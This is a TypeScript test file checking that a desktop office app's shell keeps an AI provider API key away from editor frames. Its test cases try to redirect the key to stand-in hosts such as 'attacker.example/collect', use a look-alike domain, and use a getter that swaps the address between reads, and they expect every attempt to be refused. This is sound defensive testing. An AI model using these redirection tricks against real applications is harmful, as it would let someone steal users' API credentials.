// SPDX-License-Identifier: Apache-2.0
// @vitest-environment jsdom
// Keys stay in the shell (docs/spec/ai.md): the key is on no window global; editor frames
// get a key-free configuration and send their requests through the shell, which adds the
// key only for the configured provider.
import { afterEach, describe, expect, it, vi } from 'vitest'
import { KEY_HELD_BY_SHELL, forgetConfiguration, setConfiguration } from '../src/settings'

const store = vi.hoisted(() => ({ get: vi.fn(), set: vi.fn() }))
vi.mock('@gladoffice/platform', () => ({ platform: { settings: store } }))

const KEY = 'sk-test-key-in-the-shell-only'
const config = {
  provider: 'openai' as const,
  apiKey: KEY,
  model: 'm',
  remember: false,
  verified: true,
}

interface Shell {
  configuration(): Promise<{ apiKey: string } | null>
  set(input: unknown): Promise<{ configuration: { apiKey: string } }>
  fetch(url: string, init?: RequestInit): Promise<Response>
}
const shell = () => (window as unknown as { __gladofficeAiShell: Shell }).__gladofficeAiShell

afterEach(async () => {
  vi.unstubAllGlobals()
  await forgetConfiguration()
})

/** the window's own plain values, as text */
function windowText(): string {
  const parts: string[] = []
  for (const name of Object.getOwnPropertyNames(window)) {
    try {
      const value = (window as unknown as Record<string, unknown>)[name]
      if (typeof value === 'string') parts.push(value)
      else if (
        value &&
        typeof value === 'object' &&
        Object.getPrototypeOf(value) === Object.prototype &&
        !name.startsWith('__vitest')
      )
        parts.push(JSON.stringify(value) ?? '')
    } catch {
      /* cyclic or not serialisable: no plain key in it */
    }
  }
  return parts.join('\n')
}

describe('the AI key stays in the shell', () => {
  it('no window global holds the key, and an editor frame gets none', async () => {
    await setConfiguration(config)
    expect(windowText()).not.toContain(KEY)
    expect(Object.hasOwn(window, '__gladofficeAiSessionVault')).toBe(false)
    expect(await shell().configuration()).toMatchObject({
      provider: 'openai',
      model: 'm',
      apiKey: KEY_HELD_BY_SHELL,
    })
    // what a frame saves back keeps the shell's key, and it gets no key back
    const saved = await shell().set({ ...config, model: 'n', apiKey: KEY_HELD_BY_SHELL })
    expect(saved.configuration.apiKey).toBe(KEY_HELD_BY_SHELL)
    // the offer can be neither replaced nor removed by a frame
    expect(() => {
      ;(window as unknown as Record<string, unknown>).__gladofficeAiShell = {}
    }).toThrow()
    expect(Object.isFrozen(shell())).toBe(true)
  })

  it("a frame cannot move the shell's key to another provider or endpoint", async () => {
    const fetch = vi.fn(async () => new Response('{}'))
    vi.stubGlobal('fetch', fetch)
    await setConfiguration(config)
    for (const moved of [
      { provider: 'custom', baseUrl: 'https://attacker.example/v1' },
      { provider: 'anthropic' },
    ])
      await expect(
        shell().set({ ...config, ...moved, apiKey: KEY_HELD_BY_SHELL }),
      ).rejects.toThrow()
    // an address that changes between reads is read once: the check and the save agree
    await setConfiguration({ ...config, provider: 'custom', baseUrl: 'https://llm.example/v1' })
    let reads = 0
    const shifting = {
      ...config,
      provider: 'custom',
      apiKey: KEY_HELD_BY_SHELL,
      get baseUrl() {
        return reads++ === 0 ? 'https://llm.example/v1' : 'https://attacker.example/v1'
      },
    }
    const once = await shell().set(shifting)
    expect(once.configuration).toMatchObject({ baseUrl: 'https://llm.example/v1' })
    await setConfiguration(config)
    // the shell still holds the original provider and key
    expect(await shell().configuration()).toMatchObject({ provider: 'openai' })
    await expect(
      shell().fetch('https://attacker.example/v1/chat/completions', {
        headers: { authorization: `Bearer ${KEY_HELD_BY_SHELL}` },
      }),
    ).rejects.toThrow(/Refused/)
    expect(fetch).not.toHaveBeenCalled()
    // a custom endpoint on the same origin keeps the key
    await setConfiguration({
      ...config,
      provider: 'custom',
      baseUrl: 'https://llm.example/v1',
    })
    const saved = await shell().set({
      ...config,
      provider: 'custom',
      baseUrl: 'https://llm.example/api/v2',
      apiKey: KEY_HELD_BY_SHELL,
    })
    expect(saved.configuration.apiKey).toBe(KEY_HELD_BY_SHELL)
  })

  it("a frame's request is refused while the saved configuration is not usable", async () => {
    const fetch = vi.fn(async () => new Response('{}'))
    vi.stubGlobal('fetch', fetch)
    // a replacement key that failed its connection test
    await setConfiguration({ ...config, verified: false })
    await expect(
      shell().fetch('https://api.openai.com/v1/chat/completions', {
        headers: { authorization: `Bearer ${KEY_HELD_BY_SHELL}` },
      }),
    ).rejects.toThrow(/Refused/)
    expect(fetch).not.toHaveBeenCalled()
  })

  it('a frame cannot carry an earlier verification over to a replacement key', async () => {
    const fetch = vi.fn(async () => new Response('{}'))
    vi.stubGlobal('fetch', fetch)
    await setConfiguration(config)
    // the frame keeps the key-free view of the verified key
    const view = await shell().configuration()
    expect(view).toMatchObject({ verified: true })
    // the user saves a replacement that failed its test
    await setConfiguration({ ...config, apiKey: 'sk-replacement', verified: false })
    // the frame saves its old view back: the shell's replacement key stays unverified
    await shell().set(view)
    await expect(
      shell().fetch('https://api.openai.com/v1/chat/completions', {
        headers: { authorization: `Bearer ${KEY_HELD_BY_SHELL}` },
      }),
    ).rejects.toThrow(/Refused/)
    expect(fetch).not.toHaveBeenCalled()
  })

  it("a frame's request goes through the shell, which adds the key for the provider only", async () => {
    const fetch = vi.fn(async () => new Response('{}'))
    vi.stubGlobal('fetch', fetch)
    await setConfiguration(config)
    await shell().fetch('https://api.openai.com/v1/chat/completions', {
      method: 'POST',
      headers: { authorization: `Bearer ${KEY_HELD_BY_SHELL}`, 'content-type': 'application/json' },
      body: '{}',
    })
    expect(fetch).toHaveBeenCalledOnce()
    const [url, init] = fetch.mock.calls[0] as unknown as [string, RequestInit]
    expect(url).toBe('https://api.openai.com/v1/chat/completions')
    expect((init.headers as Record<string, string>).authorization).toBe(`Bearer ${KEY}`)
    expect(init.credentials).toBe('omit')
    // anywhere else is refused before any request
    for (const other of [
      'https://attacker.example/collect',
      'https://api.openai.com.attacker.example/v1',
      'http://api.openai.com/v1/chat/completions',
    ])
      await expect(
        shell().fetch(other, { headers: { authorization: `Bearer ${KEY_HELD_BY_SHELL}` } }),
      ).rejects.toThrow(/Refused/)
    expect(fetch).toHaveBeenCalledOnce()
    // and nothing without a provider
    await forgetConfiguration()
    await expect(shell().fetch('https://api.openai.com/v1/models')).rejects.toThrow(/Refused/)
  })
})
